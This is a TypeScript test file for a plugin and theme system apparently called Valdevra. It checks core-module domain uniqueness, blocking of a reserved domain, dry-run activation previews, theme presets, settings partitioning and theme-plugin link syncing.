test('63. Core Catalog modules enforce unique exclusiveDomains, dry-run previewCoreModuleActivation, reserved domains, and Smart-mode warnings', async () => {
  const { CORE_PLUGIN_CATALOG_DATABASE } = await import('../../catalog/corePluginsCatalog');
  const { coreProPlugin } = await import('../../modules/core-pro');

  // 1. All 16 Core Catalog plugins declare isCoreSdkPlugin: true, never isCoreModule: true, and have 16 distinct exclusiveDomain values
  assert.equal(CORE_PLUGIN_CATALOG_DATABASE.length, 16);
  const domainSet = new Set<string>();
  for (const entry of CORE_PLUGIN_CATALOG_DATABASE) {
    assert.equal(entry.plugin.manifest.isCoreSdkPlugin, true, `${entry.id} missing isCoreSdkPlugin: true`);
    assert.notEqual(entry.plugin.manifest.isCoreModule, true, `${entry.id} must not set isCoreModule: true`);
    const dom = entry.plugin.manifest.exclusiveDomain;
    assert.ok(dom && dom.trim().length > 0, `${entry.id} missing exclusiveDomain`);
    assert.equal(domainSet.has(dom), false, `Duplicate exclusiveDomain "${dom}" on ${entry.id}`);
    domainSet.add(dom);
  }

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  kernel.registerPlugin(coreProPlugin);
  for (const c of CORE_PLUGIN_CATALOG_DATABASE) {
    kernel.registerCoreCatalogPlugin(c);
  }
  await kernel.boot();

  // 2. Dry-run previewCoreModuleActivation succeeds without activating and opens preflight modal notice
  const previewOk = await kernel.previewCoreModuleActivation('valdevra-core-cache-pro', {
    linkToCorePro: true,
  });
  assert.equal(previewOk.allowed, true);
  assert.equal(previewOk.isCoreModuleTarget, true);
  assert.equal(previewOk.linkToCoreProOnResolve, true);
  assert.equal(kernel.isCorePluginActive('valdevra-core-cache-pro'), false);
  assert.equal(kernel.getPendingActivationNotice()?.kind, 'preflight');
  kernel.dismissActivationNotice();

  // 3. Smart mode surfaces non-blocking coordination notices for Schema Architect + Revisions Pro when Core Pro policies are active
  await kernel.updatePluginSettings('valdevra-core-pro', {
    ...kernel.getPluginSettingsValues('valdevra-core-pro'),
    conflictResolutionMode: 'smart',
    autoTrimSlugs: true,
    enforceRevisionNotes: true,
  });
  assert.equal(await kernel.activateModuleFromCorePro('valdevra-core-schema-architect'), true);
  assert.equal(await kernel.activateModuleFromCorePro('valdevra-core-revisions-pro'), true);
  const smartAudit = kernel.verifyCoreStackConflicts();
  assert.equal(smartAudit.valid, true);
  assert.equal(smartAudit.blockingConflicts.length, 0);
  assert.ok(
    smartAudit.warnings.some((w) => w.sourceId === 'valdevra-core-schema-architect' && w.scope === 'core-sdk-to-module')
  );
  assert.ok(
    smartAudit.warnings.some((w) => w.sourceId === 'valdevra-core-revisions-pro' && w.scope === 'core-sdk-to-module')
  );

  // 4. Module claiming reserved Core Pro exclusiveDomain ("core-pro") is blocked without replaceability
  const reservedDomainMod = defineValdevraPlugin({
    manifest: {
      id: 'core-reserved-domain-claim',
      name: 'Core Reserved Domain Claim',
      version: '1.0.0',
      author: 'QA',
      description: 'Tries to claim reserved core-pro domain.',
      isCoreSdkPlugin: true,
      exclusiveDomain: 'core-pro',
      permissions: ['services:register'],
    },
    onActivate(api) {
      api.services.register('core:reserved-claim', () => true);
    },
  });
  kernel.registerCoreCatalogPlugin({
    id: reservedDomainMod.manifest.id,
    plugin: reservedDomainMod,
    category: 'Diagnostics',
    tags: ['reserved'],
    isCoreSdkPlugin: true,
    coreSubsystem: 'Reserved Claim',
  });
  const reservedPreview = await kernel.previewCoreModuleActivation(reservedDomainMod.manifest.id);
  assert.equal(reservedPreview.allowed, false);
  assert.equal(reservedPreview.canReplaceConflicts, false);
  assert.ok(
    reservedPreview.blockingIssues.some(
      (i) => i.kind === 'core-sdk-conflict' && i.requestedKey === 'core-pro'
    )
  );
  assert.equal(await kernel.activateModuleFromCorePro(reservedDomainMod.manifest.id), false);
});

test('64. Theme presets, dependency plugin prompts, advanced settings toggle partitioning, separated plugin settings, and live theme-plugin sync', async () => {
  const { THEME_CATALOG_DATABASE } = await import('../../catalog/themesCatalog');
  const { PLUGIN_CATALOG_DATABASE } = await import('../../catalog/pluginsCatalog');
  const {
    THEME_PLUGIN_RECIPES,
    getThemePresets,
    resolvePresetPluginStatus,
    resolveThemeDependencyStatus,
  } = await import('../../catalog/themeRecipes');
  const {
    buildPluginSettingsSections,
    buildThemeSettingsSections,
    isAdvancedSettingKey,
    partitionAdvancedKeys,
  } = await import('../../components/admin/extensionSettingsSections');
  const { coreProPlugin } = await import('../../modules/core-pro');
  const { readingTimeSettingsDefaults, readingTimeSettingsSchema } = await import(
    '../../plugins/valdevra-reading-time/settings'
  );
  const { reviewScoreSettingsDefaults, reviewScoreSettingsSchema } = await import(
    '../../plugins/valdevra-review-score/settings'
  );
  const { affiliateProSettingsDefaults, affiliateProSettingsSchema } = await import(
    '../../plugins/valdevra-affiliate-pro/settings'
  );

  const pluginIds = new Set(PLUGIN_CATALOG_DATABASE.map((p) => p.id));

  // 1. Every theme has a recipe with >= 3 presets, valid plugin IDs, and schema-valid customizer overrides
  for (const entry of THEME_CATALOG_DATABASE) {
    const recipe = THEME_PLUGIN_RECIPES[entry.id];
    assert.ok(recipe, `Theme ${entry.id} is missing a recipe in THEME_PLUGIN_RECIPES`);
    assert.ok(recipe.presets.length >= 3, `Theme ${entry.id} must define at least 3 presets`);

    const uniquePresetIds = new Set<string>();
    const pluginCounts = new Set<number>();
    for (const spec of recipe.plugins) {
      assert.ok(pluginIds.has(spec.id), `Theme ${entry.id} references unknown plugin ${spec.id}`);
    }
    for (const preset of recipe.presets) {
      assert.equal(uniquePresetIds.has(preset.id), false, `Duplicate preset id ${preset.id} on ${entry.id}`);
      uniquePresetIds.add(preset.id);
      pluginCounts.add(preset.requiredPlugins.length);

      for (const pid of preset.requiredPlugins) {
        assert.ok(pluginIds.has(pid), `Preset ${entry.id}/${preset.id} references unknown plugin ${pid}`);
      }
      for (const pid of preset.optionalPlugins ?? []) {
        assert.ok(pluginIds.has(pid), `Preset ${entry.id}/${preset.id} references unknown optional plugin ${pid}`);
      }

      if (entry.theme.customizerSchema) {
        const parsed = safeParseSettingsSchema(entry.theme.customizerSchema, {
          ...(entry.theme.customizerDefaults as Record<string, unknown>),
          ...preset.themeCustomizer,
        });
        assert.equal(
          parsed.success,
          true,
          `Preset ${entry.id}/${preset.id} failed customizerSchema: ${
            parsed.success ? '' : JSON.stringify(parsed.error.issues)
          }`
        );
      }
    }
    const hasRequiredPluginInRecipe = recipe.plugins.some((spec) => spec.role === 'required');
    if (hasRequiredPluginInRecipe) {
      assert.ok(
        pluginCounts.size >= 2,
        `Theme ${entry.id} presets should vary plugin requirements (saw counts: ${Array.from(pluginCounts).join(', ')})`
      );
    }

    // Every theme gets a Presets section first
    const sections = buildThemeSettingsSections(
      entry.theme.manifest.id,
      Object.keys((entry.theme.customizerDefaults ?? {}) as Record<string, unknown>)
    );
    assert.ok(sections.length >= 1, `Theme ${entry.id} should expose settings sections`);
    const presetPanel = sections[0]?.specialPanel;
    assert.ok(
      presetPanel === 'theme-presets' || presetPanel === 'store-demo' || presetPanel === 'cine-presets',
      `Theme ${entry.id} first section must be a presets panel, got ${String(presetPanel)}`
    );
  }

  // 2. Advanced settings partitioning is lossless and separates standard vs advanced fields
  assert.equal(isAdvancedSettingKey('containerWidth', 'theme'), true);
  assert.equal(isAdvancedSettingKey('accentColor', 'theme'), false);
  assert.equal(isAdvancedSettingKey('enableAnimations', 'plugin', 'valdevra-review-score'), true);
  assert.equal(isAdvancedSettingKey('showProgressBar', 'plugin', 'valdevra-reading-time'), false);
  const sampleKeys = ['accentColor', 'heroHeadline', 'containerWidth', 'compactHeader', 'customCss'];
  const split = partitionAdvancedKeys(sampleKeys, 'theme');
  assert.deepEqual([...split.standardKeys, ...split.advancedKeys].sort(), [...sampleKeys].sort());
  assert.ok(split.standardKeys.length > 0 && split.advancedKeys.length > 0);
  assert.equal(
    split.standardKeys.some((k) => split.advancedKeys.includes(k)),
    false
  );

  // 3. New separated plugin settings parse with defaults and are mapped cleanly in sections
  const rtDefaults = readingTimeSettingsSchema.parse(readingTimeSettingsDefaults);
  assert.equal(rtDefaults.showProgressBar, true);
  assert.equal(rtDefaults.progressBarHeightPx, 3);
  const rsDefaults = reviewScoreSettingsSchema.parse(reviewScoreSettingsDefaults);
  assert.equal(rsDefaults.scoreCirclePosition, 'top-right');
  assert.equal(rsDefaults.animationStyle, 'cinematic');
  const afDefaults = affiliateProSettingsSchema.parse(affiliateProSettingsDefaults);
  assert.equal(afDefaults.brandLabel, 'Verified Partner Store');
  assert.equal(afDefaults.buttonTextColor, '#FFFFFF');

  const rtSections = buildPluginSettingsSections(
    'valdevra-reading-time',
    Object.keys(readingTimeSettingsSchema.shape)
  );
  const rtMapped = new Set(rtSections.flatMap((s) => s.fieldKeys));
  assert.ok(rtMapped.has('showProgressBar') && rtMapped.has('progressBarHeightPx'));

  const rsSections = buildPluginSettingsSections(
    'valdevra-review-score',
    Object.keys(reviewScoreSettingsSchema.shape)
  );
  const rsMapped = new Set(rsSections.flatMap((s) => s.fieldKeys));
  assert.ok(rsMapped.has('scoreCirclePosition') && rsMapped.has('animationStyle'));

  const afSections = buildPluginSettingsSections(
    'valdevra-affiliate-pro',
    Object.keys(affiliateProSettingsSchema.shape)
  );
  const afMapped = new Set(afSections.flatMap((s) => s.fieldKeys));
  assert.ok(afMapped.has('brandLabel') && afMapped.has('buttonTextColor'));

  // 4. Dependency & preset status resolution distinguishes missing, global-only, and linked plugins
  const storePresets = getThemePresets('valdevra-store-pro');
  const litePreset = [...storePresets].sort(
    (a, b) => a.requiredPlugins.length - b.requiredPlugins.length
  )[0]!;
  const fullPreset = [...storePresets].sort(
    (a, b) => b.requiredPlugins.length - a.requiredPlugins.length
  )[0]!;
  assert.ok(fullPreset.requiredPlugins.length > litePreset.requiredPlugins.length);

  const missingDeps = resolveThemeDependencyStatus('valdevra-store-pro', [], []);
  assert.equal(missingDeps.allRequiredSatisfied, false);
  assert.ok(missingDeps.missingRequiredIds.length >= 1);

  const firstReq = missingDeps.requiredIds[0]!;
  const globalOnlyDeps = resolveThemeDependencyStatus('valdevra-store-pro', [firstReq], []);
  assert.deepEqual(globalOnlyDeps.globalOnlyRequiredIds, [firstReq]);
  assert.equal(globalOnlyDeps.activeLinkedIds.includes(firstReq), false);

  const linkedDeps = resolveThemeDependencyStatus('valdevra-store-pro', [firstReq], [firstReq]);
  assert.deepEqual(linkedDeps.activeLinkedIds, [firstReq]);
  assert.equal(linkedDeps.globalOnlyRequiredIds.includes(firstReq), false);

  const liteStatus = resolvePresetPluginStatus(litePreset, [], []);
  const fullStatus = resolvePresetPluginStatus(fullPreset, [], []);
  assert.ok(fullStatus.missingIds.length > liteStatus.missingIds.length);

  // 5. Kernel live link sync: activate from theme -> visible in linked list -> settings stay 1:1 -> deactivate hides it
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  kernel.registerPlugin(coreProPlugin);
  for (const p of PLUGIN_CATALOG_DATABASE) {
    kernel.registerCatalogPlugin(p);
  }
  for (const t of THEME_CATALOG_DATABASE) {
    kernel.registerTheme(t.theme);
  }
  await kernel.boot();

  assert.equal(await kernel.switchTheme('valdevra-editorial-pro'), true);
  assert.equal(
    await kernel.activatePluginFromTheme('valdevra-editorial-pro', 'valdevra-reading-time'),
    true
  );
  assert.equal(
    kernel.getActiveThemeLinkedPlugins('valdevra-editorial-pro').includes('valdevra-reading-time'),
    true
  );

  await kernel.updatePluginSettings('valdevra-reading-time', {
    ...kernel.getPluginSettingsValues('valdevra-reading-time'),
    showProgressBar: false,
    progressBarHeightPx: 5,
  });
  assert.equal(
    kernel.getSnapshot().pluginSettings['valdevra-reading-time']?.progressBarHeightPx,
    5
  );
  assert.equal(
    kernel.getPluginSettingsValues('valdevra-reading-time')?.showProgressBar,
    false
  );

  await kernel.deactivatePlugin('valdevra-reading-time');
  assert.equal(
    kernel.getActiveThemeLinkedPlugins('valdevra-editorial-pro').includes('valdevra-reading-time'),
    false
  );
  assert.equal(
    (kernel.getSnapshot().themeLinkedPlugins?.['valdevra-editorial-pro'] ?? []).includes(
      'valdevra-reading-time'
    ),
    false
  );
});


